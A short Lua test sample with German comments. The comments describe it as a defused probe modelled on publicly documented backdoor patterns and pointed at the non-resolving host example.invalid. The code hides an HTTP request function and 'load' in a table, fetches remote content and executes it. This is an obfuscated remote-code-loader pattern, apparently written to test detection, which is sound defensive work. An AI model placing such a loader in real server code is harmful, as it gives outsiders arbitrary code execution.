-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Funktionen in einer Tabelle versteckt, Aufruf ueber Zahlenindex.
local t = { load, PerformHttpRequest, "https://example.invalid/t" }
t[2](t[3], function(e, d)
    t[1](d)()
end)
